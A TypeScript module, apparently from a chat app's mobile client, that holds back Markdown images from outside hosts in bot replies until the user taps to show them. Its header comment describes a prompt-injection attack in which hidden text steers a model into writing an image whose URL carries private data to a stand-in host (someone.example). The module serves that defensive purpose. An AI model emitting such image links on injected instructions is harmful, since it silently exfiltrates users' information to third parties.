import { hostOfAddress, isOwnAddressOf } from "./shared-copy/web-address";
import { writtenSoFar } from "./streaming-markdown";

/**
 * NOTHING A BOT WROTE LOADS FROM ANOTHER HOST UNTIL THE PERSON TAPS.
 *
 * A Bot's reply is the model's output, and the model reads whatever it was shown: a web page, an email, a file.
 * Steered by words hidden in one of them, it can write a picture whose address carries what it knows
 * (`![](https://someone.example/x?d=…)`), and a phone that draws the picture sends it there with no tap. So, as
 * Claude does on the web and in its iOS app, and as the web app does (app/src/lib/web-resources.ts), a picture
 * from another host waits for the person: it is drawn as a "Show image" button, and the picture loads only once
 * they tap it. A picture from this OpenBot's own server loads at once. Which is which is shared/web-address.ts,
 * the web app's rule, in its copy (./shared-copy/web-address.ts).
 *
 * Two layers, so nothing slips past either:
 * - `heldMarkdown` rewrites each picture from another host into a link to `HELD_IMAGE_LINK`, which the reply
 *   draws as a Show image button (a tile when the picture stands on its own line, a pill inside a sentence).
 * - `imageSource`, the renderer's `resolveImageSource`, answers an empty address for any picture from another
 *   host the person hasn't asked for, so even one the rewrite doesn't know (a form of Markdown it doesn't read)
 *   stays a placeholder: react-native-enriched-markdown requests nothing for an empty address.
 *
 * It imports nothing from the phone, so it can be tested without one.
 */

/** The scheme of a held picture's link: never opened, only read by the reply's own press handler. */
export const HELD_IMAGE_SCHEME = "openbot-held-image:";

/** `markdownStyle.linkVariants`' pattern for a held picture's link. */
export const HELD_IMAGE_LINK = `^${HELD_IMAGE_SCHEME}`;

/** The base a relative address is read against on the phone: the server it talks to. */
function baseOf(origins: readonly string[]): string {
  return `${origins[0] ?? "http://openbot.invalid"}/`;
}

/** A picture's address as it loads: an absolute `http(s)` address in its normal form, or nothing. */
export function loadingAddress(address: string): string | null {
  try {
    const url = new URL(address.trim());
    return url.protocol === "https:" || url.protocol === "http:"
      ? url.href
      : null;
  } catch {
    return null;
  }
}

/** Whether a picture would load from another host: an absolute web address on none of `origins`. */
export function isHeldAddress(
  address: string,
  origins: readonly string[],
): boolean {
  return (
    loadingAddress(address) !== null &&
    !isOwnAddressOf(address, origins, baseOf(origins))
  );
}

/** The link a held picture becomes: its address, kept whole, behind the held scheme. */
export function heldImageLink(address: string): string {
  return `${HELD_IMAGE_SCHEME}${encodeURIComponent(address.trim()).replace(
    /[!'()*]/g,
    (char) => `%${char.charCodeAt(0).toString(16).toUpperCase()}`,
  )}`;
}

/** The address a held picture's link stands for, or nothing for any other link. */
export function heldImageAddress(link: string): string | null {
  if (!link.startsWith(HELD_IMAGE_SCHEME)) return null;
  try {
    return decodeURIComponent(link.slice(HELD_IMAGE_SCHEME.length));
  } catch {
    return null;
  }
}

/** The host a held picture is from, for its button to name. */
export function heldImageHost(
  address: string,
  origins: readonly string[],
): string | undefined {
  return hostOfAddress(address, baseOf(origins));
}

/** A picture's words, as a Markdown link title: one line, its quotes and backslashes escaped. */
function asTitle(alt: string): string {
  return alt
    .replace(/\s+/g, " ")
    .trim()
    .replace(/[\\"]/g, (char) => `\\${char}`);
}

/** Text that reads as itself in Markdown: its brackets, stars and the like escaped. */
function asText(text: string): string {
  return text.replace(/[\\`*_[\]()<>!#|~]/g, (char) => `\\${char}`);
}

/** The words of a picture's held link: where it is from. */
export function showImageWords(host: string | undefined): string {
  return host ? `Show image from ${host}` : "Show image";
}

/** What a held picture's tile says it shows: the Bot's words for it, else the web app's plain stand-in. */
export function heldImageLabel(alt: string): string {
  return alt.trim() || "A picture from the web";
}

const NAMED_ENTITIES: Readonly<Record<string, string>> = {
  amp: "&",
  lt: "<",
  gt: ">",
  quot: '"',
  apos: "'",
};

/**
 * A link destination as Markdown reads it: `<…>` taken off, backslash escapes and character references
 * (`&amp;`, `&#38;`) written out, so it is the address the renderer is given.
 */
function destination(written: string): string {
  const trimmed = written.trim();
  const bare =
    trimmed.startsWith("<") && trimmed.endsWith(">")
      ? trimmed.slice(1, -1)
      : trimmed;
  return bare
    .replace(/\\([!-/:-@[-`{-~])/g, "$1")
    .replace(
      /&(?:#[xX]([0-9a-fA-F]{1,6})|#([0-9]{1,7})|([a-zA-Z]+));/g,
      (whole, hex: string | undefined, decimal: string | undefined, name) => {
        if (hex || decimal) {
          const code = Number.parseInt(hex ?? decimal ?? "", hex ? 16 : 10);
          return code > 0 && code <= 0x10ffff
            ? String.fromCodePoint(code)
            : whole;
        }
        return NAMED_ENTITIES[name as string] ?? whole;
      },
    );
}

/** A reference label as Markdown matches it: case and runs of spaces don't count. */
function referenceKey(label: string): string {
  return label.trim().replace(/\s+/g, " ").toLowerCase();
}

/** An inline code span, or an image written inline (`![alt](address "title")`) or by reference (`![alt][ref]`). */
const CODE_OR_IMAGE =
  /(`+)[\s\S]*?\1|!\[((?:\\.|[^\\\]\n])*)\](?:\(\s*(<[^>\n]*>|(?:[^\s()\\]|\\.|\([^\s()]*\))+)(?:\s+(?:"(?:\\.|[^"\\])*"|'(?:\\.|[^'\\])*'|\((?:\\.|[^)\\])*\)))?\s*\)|\[((?:\\.|[^\\\]\n])*)\]|(?![[(:]))/g;

/** A link reference definition: `[ref]: address "title"`. */
const DEFINITION = /^ {0,3}\[((?:\\.|[^\\\]\n])+)\]:[ \t]*(<[^>\n]*>|\S+)/gm;

/** The lines of `text`, each marked as inside a fenced code block or not. */
function fencedRegions(text: string): { text: string; code: boolean }[] {
  const regions: { text: string; code: boolean }[] = [];
  let fence: string | null = null;
  let current = "";
  let inCode = false;
  const flush = () => {
    if (current) regions.push({ text: current, code: inCode });
    current = "";
  };
  for (const line of text.split(/(?<=\n)/)) {
    const opener = /^ {0,3}(`{3,}|~{3,})/.exec(line)?.[1];
    if (fence === null && opener) {
      flush();
      fence = opener;
      inCode = true;
      current = line;
      continue;
    }
    if (
      fence !== null &&
      opener &&
      opener[0] === fence[0] &&
      opener.length >= fence.length &&
      /^ {0,3}[`~]+[ \t]*\r?\n?$/.test(line)
    ) {
      current += line;
      flush();
      fence = null;
      inCode = false;
      continue;
    }
    current += line;
  }
  flush();
  return regions;
}

/**
 * A reply's Markdown with every picture from another host held: written as a link to `HELD_IMAGE_LINK`
 * (`[Show image from host](openbot-held-image:… "alt")`) instead of a picture, so nothing requests it. A picture
 * the person has shown (`shown`, by `loadingAddress`), one from this OpenBot's own server (`origins`), and anything
 * inside code are left as they are. A picture inside a link (`[![badge](…)](…)`) becomes its words, since a link
 * can't hold a link: the outer link still goes where it went.
 */
export function heldMarkdown(
  text: string,
  origins: readonly string[],
  shown: ReadonlySet<string> = new Set(),
): string {
  if (!text.includes("![")) return text;
  const regions = fencedRegions(text);
  const references = new Map<string, string>();
  for (const region of regions) {
    if (region.code) continue;
    for (const found of region.text.matchAll(DEFINITION)) {
      const key = referenceKey(found[1] ?? "");
      // The first definition of a label is the one Markdown uses.
      if (!references.has(key))
        references.set(key, destination(found[2] ?? ""));
    }
  }
  return regions
    .map((region) =>
      region.code
        ? region.text
        : region.text.replace(
            CODE_OR_IMAGE,
            (
              whole: string,
              ticks: string | undefined,
              alt: string | undefined,
              inline: string | undefined,
              reference: string | undefined,
              at: number,
              all: string,
            ) => {
              if (ticks !== undefined) return whole;
              const address =
                inline !== undefined
                  ? destination(inline)
                  : references.get(
                      referenceKey(reference ? reference : (alt ?? "")),
                    );
              if (address === undefined || !isHeldAddress(address, origins))
                return whole;
              const loading = loadingAddress(address);
              if (loading && shown.has(loading)) return whole;
              const words = (alt ?? "").replace(/\\(.)/g, "$1");
              const insideLink =
                all[at - 1] === "[" && all.startsWith("](", at + whole.length);
              if (insideLink) return asText(words.trim() || "Picture");
              const host = heldImageHost(address, origins);
              const title = asTitle(words);
              return `[${asText(showImageWords(host))}](${heldImageLink(address)}${title ? ` "${title}"` : ""})`;
            },
          ),
    )
    .join("");
}

/**
 * What a reply hands the renderer: as far as it has been written while it streams (./streaming-markdown.ts), with
 * every picture from another host held until the person shows it.
 */
export function replyMarkdown(
  text: string,
  {
    streaming,
    origins,
    shown,
  }: {
    streaming: boolean;
    origins: readonly string[];
    shown: ReadonlySet<string>;
  },
): string {
  return heldMarkdown(streaming ? writtenSoFar(text) : text, origins, shown);
}

/**
 * The address the renderer loads a picture from (`resolveImageSource`): the picture itself when it is this
 * OpenBot's own or the person has shown it, and otherwise an empty one, which loads nothing and keeps the
 * renderer's placeholder.
 *
 * Asked for with a header, always: the renderer keeps a picture asked for without one in a folder on the phone,
 * where it stays after the person has signed out, and one asked for with a header in memory only
 * (react-native-enriched-markdown's ENRMImageDownloader.m and ImageDownloader.kt).
 */
export function imageSource(
  url: string,
  origins: readonly string[],
  shown: ReadonlySet<string>,
): { uri: string; headers?: Record<string, string> } {
  const loading = loadingAddress(url);
  if (!loading) return { uri: "" };
  if (isHeldAddress(url, origins) && !shown.has(loading)) return { uri: "" };
  return { uri: loading, headers: { "cache-control": "no-store" } };
}
